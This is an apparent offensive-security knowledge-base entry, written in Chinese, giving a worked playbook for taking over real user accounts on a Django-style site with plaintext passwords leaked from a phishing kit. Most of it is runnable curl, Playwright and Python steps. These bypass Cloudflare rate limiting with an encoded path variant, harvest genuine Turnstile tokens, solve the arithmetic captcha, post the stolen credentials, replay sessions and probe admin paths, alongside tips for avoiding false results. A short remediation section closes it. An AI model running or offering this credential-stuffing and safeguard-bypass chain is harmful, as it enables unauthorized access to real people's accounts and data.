# kit 明文凭据跨站复用 → 自建 Django 风格站点 /auth/ 登录真实用户账号接管

## 一句话
钓鱼 kit 把受害者提交的明文账号口令落盘成可未认证下载的文本（kb#50233）；受害者在多站点复用同一口令，
于是这些明文就是 apex 站点的口令。用 apex 原生登录管线（Turnstile + 算术图形码 + CSRF）逐个投递，
`302 → /profile/` 即真实账号接管。本条同时实测：这条链**拿不到管理后台**。

## 适用范围
- 目标：自建 Django 风格登录栈，`/auth/` 表单（csrfmiddlewaretoken / login / password / captcha /
  captcha_nonce / cf-turnstile-response），登录后 `/profile/`、`/history/` 等认证态页面。
- 凭据源：同运营方 Laravel 钓鱼/仿牌 kit 的 `login_data.txt` / `register_data.txt`（打法见 kb#50233）。
- 入口：`/auth/.%2f`（绕 Cloudflare 1015 的路径归一化变体，机制与实测见 kb#35035）。

## 判决表（唯一可信判据）
| 观测 | 结论 |
|---|---|
| POST → `302 Location: /profile/` | **命中**，口令成立，账号可接管 |
| POST → `302 Location: /auth/2fa/` | 口令成立但该账号启用 2FA（需第二因素，见 kb#27957） |
| POST → `200` 且正文 `Invalid login or password` | 口令不成立 |
| GET /profile/ 无会话 → `302 → /auth/` | 未认证基线（必做） |
| 持会话 GET /staff/ 等 → `302 → /` | 角色门禁有效，**不是**后台可达 |

命中率天然很低：本例 30 组泄露凭据只中 2 组。批量失败不等于打法错，别因此换思路。

## 手工步骤

### 0) 前置能力检查
```bash
# Turnstile 必须真过：headless 基本必挂
xvfb-run -a python3 - <<'PY'
from playwright.sync_api import sync_playwright
with sync_playwright() as p:
    b = p.chromium.launch(headless=False)   # 关键：False
    pg = b.new_page(); pg.goto("https://<TARGET>/auth/.%2f")
    print(pg.title()); b.close()
PY
```

### 1) 取表单种子（GET 变体，不计数）
```bash
curl -sS --noproxy '*' -c cj.txt -D - https://<TARGET>/auth/.%2f -o login.html
# 判据：200，正文含 csrfmiddlewaretoken / captcha_nonce / turnstile sitekey
grep -oE 'name="(csrfmiddlewaretoken|captcha_nonce)" value="[^"]+"' login.html
# 负向对照（关键）：未编码点段会被 CF 规范化
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' https://<TARGET>/auth/./   # 期望 429
```

### 2) 取图形码答案 + nonce
```bash
# 带 csrftoken cookie 与 X-CSRFToken 头
curl -sS --noproxy '*' -b cj.txt -H "X-CSRFToken: <csrftoken>" \
  https://<TARGET>/get_new_captcha/
# 200 {"img":"<b64 png>","captcha_nonce":"<nonce>"} → 解码算术题求答案（一次性）
```

### 3) 取真实 Turnstile token 并投递
```python
# 有头浏览器里取 token（单次有效，别复用）
token = pg.evaluate("""async () => await new Promise(res => {
  turnstile.render('#cf-turnstile', {
    sitekey: '<SITEKEY>',
    callback: t => res(t),
    'error-callback': () => res(null)
  });
})""")

data = {
    "csrfmiddlewaretoken": csrf,
    "login": user, "password": pw,
    "captcha": str(answer), "captcha_nonce": nonce,
    "cf-turnstile-response": token,
}
r = s.post("https://<TARGET>/auth/.%2f", data=data, allow_redirects=False,
           headers={"Origin": "https://<TARGET>", "Referer": "https://<TARGET>/auth/"})
# 判据：r.status_code == 302 and r.headers["Location"] == "/profile/"
```

### 4) 复核 + 会话重放（防假阳性）
```bash
# 用同一会话（或把 sessionid 搬进全新上下文、不重新登录）
curl -sS --noproxy '*' -b "sessionid=<SID>; csrftoken=<CSRF>" https://<TARGET>/profile/ -o p.html
# 判据：200，正文含 "Account · <user> · ..." 与 /logout/；再 GET /history/ 200 证明认证态数据可读
```

### 5) 必做的负边界（把权限钉死）
```bash
for p in /staff/ /staff/users/ /seller/ /seller/withdrawal/ /seller/upload/ \
         /admin/ /dashboard/ /users/ /orders/ /wallet/; do
  printf '%-24s ' "$p"
  curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{redirect_url}\n' \
    -b "sessionid=<SID>" "https://<TARGET>$p"
done
# 全部 302 → /   ⇒ 角色门禁有效，普通用户升不到后台
# 个别 200 但正文是 WAF decoy（本例 "YOU BE REJECT"）⇒ 不是后台，别写进报告
```

## 常见失败原因
1. **只 GET 不 POST**：只能证明能读登录页，不能证明认证链被击穿。
2. **忘 Origin/Referer**：nginx 直接 403，会被误读成「变体不通」。
3. **用 `/auth/./` 或 `/auth//`**：CF 自己会规范化，仍 429；必须 `%2f` 编码。
4. **Turnstile token 复用**：一次性，第二次请求必失败；同理 `captcha_nonce` 一 nonce 配一码。
5. **并发投递**：触发 Turnstile 重渲染，出现「不可判定」，串行更稳。
6. **把 200 的 WAF decoy 当后台**：一定要看正文与 `/logout/`、`Account ·` 这类真实渲染标记。
7. **把 profile HTML 里的 `role` 当角色字段**：多为 ARIA role，假线索。

## 影响口径
- 已达成：真实用户账号接管（认证态数据访问：个人资料、余额、订单、充值/退款历史）。
- 未达成：管理员后台控制权（本条链的可达面上不存在）。
- 写侧（改余额/下单/提现）结构性存在但本轮按只读口径未执行，报告里应明确写「未实测」。

## 修复方向
1. 下线可未认证访问的 kit 落盘文件（`login_data.txt` / `register_data.txt` / `secret_data.txt`），删明文凭据并审计泄露规模。
2. 任何口令不得明文落盘；对受影响账号全量强制重置口令 + 强制 2FA。
3. 部署泄露口令比对（HIBP 类）与跨站复用告警；`/auth/` 及 `.%2f` 等归一化别名统一限速。
4. 会话 Cookie 加 Secure/HttpOnly/SameSite，缩短有效期，异常来源强制重新认证。

## 关联条目
- kb#35035 入口机制：`/auth/.%2f` 绕 CF 1015 限速
- kb#27964 同 sitekey 镜像站服务端签发 Turnstile token
- kb#43552 空 cf-turnstile-response 被当「未提交」跳过 + 算术码自动化
- kb#27957 口令正确但需 2FA 时的第二因素强度验证
- kb#50233 凭据来源：kit 明文落盘可未认证直读
